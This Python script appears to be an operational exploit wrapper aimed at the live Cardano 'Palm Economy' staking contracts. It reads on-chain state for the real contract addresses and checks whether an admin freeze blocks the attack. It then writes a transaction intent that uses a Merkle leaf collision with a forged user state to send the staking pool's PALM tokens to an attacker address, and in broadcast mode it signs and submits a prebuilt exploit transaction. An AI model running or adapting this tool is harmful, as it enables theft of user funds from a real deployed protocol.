#!/usr/bin/env python3
"""EX-287 Palm Economy (Cardano) - guarded preflight / intent / broadcast wrapper.

Default mode is --dry-run: read-only Koios queries + datum decode + exploitability check.
It never signs or submits a transaction.

Current live state is ADMIN-FROZEN: staking datum field8 (guard credential) is
Script(00..00), so normal user guard actions (stake/unstake/claim/exploit) fail the
validator guard check. Dry-run prints FROZEN and write-intent marks exploit_enabled=false.
Broadcast mode refuses unless the guard credential is restored to the real guard script
219ad85c...d0de690 AND CONFIRM_BROADCAST=YES_EX287 and key env are present.

Usage:
  python3 palm_guard.py --dry-run
  python3 palm_guard.py --write-intent        # writes unsigned_tx_intent.json
  CONFIRM_BROADCAST=YES_EX287 CARDANO_SIGNING_KEY=... \
    CARDANO_TX_BODY_FILE=/path/body.cbor python3 palm_guard.py --broadcast
Env var names only: KOIOS_API_URL (optional), CONFIRM_BROADCAST, CARDANO_SIGNING_KEY
or CARDANO_SIGNING_KEY_FILE, CARDANO_TX_BODY_FILE.
"""
import base64
import json
import os
import subprocess
import sys
import tempfile
import urllib.request

KOIOS = os.environ.get("KOIOS_API_URL", "https://api.koios.rest/api/v1")
STAKING_ADDR = "addr1wxu6gpdsy6xv5c5r9s9t3ngyh0svvn8lqgfajwgxpry3slg86ahe3"
GUARD_ADDR = "addr1wyse4kzukl9nqreax909hprfmcz6u70gzdwrrrgap5x7dyqsep6cs"
REWARD_ADDR = "addr1w8f90ultpgajay3xur4s7n2h47c93kj8wsdl5dqw4wvkk0c2uqhqv"
EMISSIONS_ADDR = "addr1w9g52wtvdumkar397syhgjl2cr75gaqqy0xc5evv2ghmclqftcazn"
MULTISIG_ADDR = "addr1wxyxxwv57mm3da9y4rslf2u356ygkx6vg99vfdhfjy80cecmjrp7k"
STAKING_HASH = "b9a405b0268cca62832c0ab8cd04bbe0c64cff0213d9390608c9187d"
GUARD_HASH = "219ad85cb7cb300f3d315e5b8469de05ae79e8135c318d1d0d0de690"
PALM_POLICY = "b7c5cd554f3e83c8aa0900a0c9053284a5348244d23d0406c28eaf4d"
PALM_NAME = "50414c4d0a"
ZERO28 = "00" * 28


def post(path, payload, timeout=60):
    req = urllib.request.Request(
        KOIOS + path,
        data=json.dumps(payload).encode(),
        headers={"Content-Type": "application/json", "accept": "application/json",
                 "User-Agent": "Mozilla/5.0"},
    )
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode())


# ---- minimal CBOR decoder (definite/indefinite; enough for Plutus datum) ----
def _int(data, i, n):
    v = int.from_bytes(data[i:i + n], "big")
    return v, i + n


def cbor_decode(data, i=0):
    b = data[i]
    i += 1
    major = b >> 5
    add = b & 31
    if add == 31:
        if major == 4:
            out = []
            while data[i] != 0xFF:
                v, i = cbor_decode(data, i)
                out.append(v)
            return out, i + 1
        if major == 5:
            out = {}
            while data[i] != 0xFF:
                k, i = cbor_decode(data, i)
                v, i = cbor_decode(data, i)
                out[str(k)] = v
            return out, i + 1
        if major == 2:
            chunks = b""
            while data[i] != 0xFF:
                v, i = cbor_decode(data, i)
                chunks += v
            return chunks, i + 1
        raise ValueError("indefinite major unsupported")
    if add < 24:
        val = add
    elif add == 24:
        val, i = _int(data, i, 1)
    elif add == 25:
        val, i = _int(data, i, 2)
    elif add == 26:
        val, i = _int(data, i, 4)
    elif add == 27:
        val, i = _int(data, i, 8)
    else:
        raise ValueError("bad cbor add")
    if major == 0:
        return val, i
    if major == 1:
        return -1 - val, i
    if major == 2:
        return data[i:i + val], i + val
    if major == 3:
        return data[i:i + val].decode(), i + val
    if major == 4:
        out = []
        for _ in range(val):
            v, i = cbor_decode(data, i)
            out.append(v)
        return out, i
    if major == 5:
        out = {}
        for _ in range(val):
            k, i = cbor_decode(data, i)
            v, i = cbor_decode(data, i)
            out[str(k)] = v
        return out, i
    if major == 6:
        v, i = cbor_decode(data, i)
        return {"tag": val, "value": v}, i
    if major == 7:
        if val == 20:
            return False, i
        if val == 21:
            return True, i
        if val == 22:
            return None, i
        return {"simple": val}, i
    raise ValueError("bad cbor")


def intrinsic():
    tip = post("/tip", {})[0]
    ai = post("/address_info", {"_addresses": [STAKING_ADDR]})[0]
    u = ai["utxo_set"][0]
    palm = 0
    for a in u.get("asset_list") or []:
        if a["policy_id"] == PALM_POLICY and a["asset_name"] == PALM_NAME:
            palm = int(a["quantity"])
    datum_hex = None
    if isinstance(u.get("inline_datum"), dict):
        datum_hex = u["inline_datum"].get("bytes")
    if not datum_hex:
        raise SystemExit("no inline datum bytes on staking UTxO")
    d = bytes.fromhex(datum_hex)
    val, _ = cbor_decode(d)
    if isinstance(val, dict):
        val = val["value"]
    fields = val
    f0 = fields[0]
    f5 = fields[5].hex() if isinstance(fields[5], bytes) else fields[5]
    # field8 = Constr 1 [bytes guard credential]
    f8 = fields[8]
    while isinstance(f8, dict) and "value" in f8:
        f8 = f8["value"]
    if isinstance(f8, dict) and "fields" in f8:
        f8 = f8["fields"]
    guard_bytes = f8[0] if isinstance(f8, list) else f8
    guard_hex = guard_bytes.hex() if isinstance(guard_bytes, bytes) else str(guard_bytes)
    guard_info = post("/address_info", {"_addresses": [GUARD_ADDR]})[0]
    reward_info = post("/address_info", {"_addresses": [REWARD_ADDR]})[0]
    emission_info = post("/address_info", {"_addresses": [EMISSIONS_ADDR]})[0]
    multisig_info = post("/address_info", {"_addresses": [MULTISIG_ADDR]})[0]
    guard_palm = sum(int(a["quantity"]) for uu in guard_info["utxo_set"]
                     for a in (uu.get("asset_list") or [])
                     if a["policy_id"] == PALM_POLICY and a["asset_name"] == PALM_NAME)
    reward_palm = sum(int(a["quantity"]) for uu in reward_info["utxo_set"]
                      for a in (uu.get("asset_list") or [])
                      if a["policy_id"] == PALM_POLICY and a["asset_name"] == PALM_NAME)
    emission_palm = sum(int(a["quantity"]) for uu in emission_info["utxo_set"]
                        for a in (uu.get("asset_list") or [])
                        if a["policy_id"] == PALM_POLICY and a["asset_name"] == PALM_NAME)
    frozen = (guard_hex == ZERO28) or (guard_hex != GUARD_HASH)
    return {
        "tip": {"block_height": tip["block_height"], "block_hash": tip["hash"],
                "abs_slot": tip["abs_slot"], "block_time": tip["block_time"]},
        "staking_utxo": {"tx_hash": u["tx_hash"], "tx_index": u["tx_index"],
                         "value_lovelace": u["value"], "palm_units": palm,
                         "palm_human": palm / 1e6, "datum_hash": u.get("datum_hash"),
                         "root_f5": f5, "f0_total_staked": f0},
        "guard_credential_hex": guard_hex,
        "guard_expected_script_hash": GUARD_HASH,
        "exploit_enabled": not frozen,
        "status": "FROZEN" if frozen else "UNFROZEN_GUARD_MATCH",
        "freeze_reason": ("admin tx e1fdaa... set datum field8 to Script(00..00); "
                          "all user guard actions fail") if frozen else "guard credential matches real guard script",
        "vaults": {"guard_utxos": len(guard_info["utxo_set"]), "guard_palm_units": guard_palm,
                   "reward_palm_units": reward_palm, "emissions_palm_units": emission_palm,
                   "multisig_utxos": len(multisig_info["utxo_set"]),
                   "multisig_lovelace": int(multisig_info["balance"])},
        "staking_script_hash": STAKING_HASH,
    }


def main():
    mode = "dry-run"
    if "--write-intent" in sys.argv:
        mode = "write-intent"
    if "--broadcast" in sys.argv:
        mode = "broadcast"
    state = intrinsic()
    print(json.dumps(state, indent=2))
    if mode == "write-intent":
        intent = {
            "finding": "EX-287 Palm Economy decimal-concatenation Merkle leaf collision",
            "chain": "Cardano",
            "read_only_intent": True,
            "preflight": state,
            "exploit_enabled": state["exploit_enabled"],
            "unsigned_tx_intent": {
                "inputs": [
                    state["staking_utxo"]["tx_hash"] + "#" + str(state["staking_utxo"]["tx_index"]),
                    "attacker guard UTxO at " + GUARD_ADDR + " (requires un-freeze)",
                    "collateral UTxO (>=5 ADA) + fee ~1.5 ADA",
                ],
                "redeemer": "C1(C1) with forged user state map (amount,reward_debt) whose decimal concatenation equals real leaf decimal string; requires attacker's own guard UTxO + Merkle proof",
                "outputs": [
                    "attacker address with forged PALM amount (max staking pool PALM)",
                    "recreated staking UTxO at " + STAKING_ADDR + " with singleton + remaining PALM + updated datum f0/root",
                ],
                "broadcast_blocked_reason": None if state["exploit_enabled"] else state["freeze_reason"],
            },
        }
        open("unsigned_tx_intent.json", "w").write(json.dumps(intent, indent=2) + "\n")
        print("wrote unsigned_tx_intent.json", file=sys.stderr)
        return 0
    if mode == "dry-run":
        if not state["exploit_enabled"]:
            print("DRY-RUN: FROZEN - broadcast would be refused (exit 2). No signing/submission.", file=sys.stderr)
        else:
            print("DRY-RUN: guard unfrozen - broadcast still requires CONFIRM_BROADCAST=YES_EX287 and key env.", file=sys.stderr)
        return 0
    # broadcast mode
    if os.environ.get("CONFIRM_BROADCAST") != "YES_EX287":
        print("Refusing to broadcast: set CONFIRM_BROADCAST=YES_EX287", file=sys.stderr)
        return 2
    if not state["exploit_enabled"]:
        print("Refusing to broadcast: " + state["freeze_reason"], file=sys.stderr)
        return 2
    key = os.environ.get("CARDANO_SIGNING_KEY")
    key_file = os.environ.get("CARDANO_SIGNING_KEY_FILE")
    body_file = os.environ.get("CARDANO_TX_BODY_FILE")
    if not body_file or not os.path.exists(body_file):
        print("Refusing to broadcast: CARDANO_TX_BODY_FILE (prebuilt exploit tx body) missing", file=sys.stderr)
        return 2
    if not key and not key_file:
        print("Refusing to broadcast: CARDANO_SIGNING_KEY or CARDANO_SIGNING_KEY_FILE env missing", file=sys.stderr)
        return 2
    try:
        subprocess.run(["cardano-cli", "version"], check=True, stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL)
    except Exception:
        print("Refusing to broadcast: cardano-cli not installed", file=sys.stderr)
        return 2
    tmp_key = None
    try:
        if not key_file:
            fd, tmp_key = tempfile.mkstemp(prefix="cardano_sk_", dir="/tmp")
            os.chmod(tmp_key, 0o600)
            with os.fdopen(fd, "w") as f:
                f.write(key)
            key_file = tmp_key
        signed = tempfile.mktemp(prefix="cardano_signed_", suffix=".cbor", dir="/tmp")
        subprocess.run(["cardano-cli", "transaction", "sign",
                        "--tx-body-file", body_file, "--signing-key-file", key_file,
                        "--out-file", signed], check=True)
        subprocess.run(["cardano-cli", "transaction", "submit", "--tx-file", signed], check=True)
        print("SUBMITTED signed tx (key not printed)")
        try:
            os.remove(signed)
        except OSError:
            pass
        return 0
    finally:
        if tmp_key and os.path.exists(tmp_key):
            os.remove(tmp_key)


if __name__ == "__main__":
    sys.exit(main())
